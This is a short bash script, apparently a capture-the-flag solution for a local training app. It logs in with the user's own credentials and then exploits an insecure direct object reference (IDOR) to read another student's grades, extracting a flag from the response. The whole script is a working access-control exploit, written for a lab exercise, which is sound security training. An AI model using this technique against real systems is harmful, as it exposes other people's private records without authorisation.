#!/usr/bin/env bash

EMAIL="benjamin@student.42.tech"
LINK="http://localhost:4942"
SUB_JDOE="z4p1cnx47mfy50f"

#Besoin du mdp pour faire un curl de connection et avoir le token dans le cookie
if [ "$#" -ne 1 ]; then
    echo "usage: bash script.sh <mdp>" >&2
    exit 1
fi

#Connection avec le mdp
curl -i -c "cookies.txt" -X POST "$LINK/login" \
  --data-urlencode "identity=$EMAIL" \
  --data-urlencode "password=$1"

#Requete IDOR : on lit les grades (notes) de jdoe en mettant SON sub, avec la session de benjamin
RESP=$(curl -s -b "cookies.txt" -X GET "$LINK/api/grades?student=$SUB_JDOE")
echo "$RESP"

#Le flag est dans le champ "flag" d'une des notes, on l'extrait
echo
echo "Flag :"
echo "$RESP" | grep -oE "FLAG\{[^}]+\}"
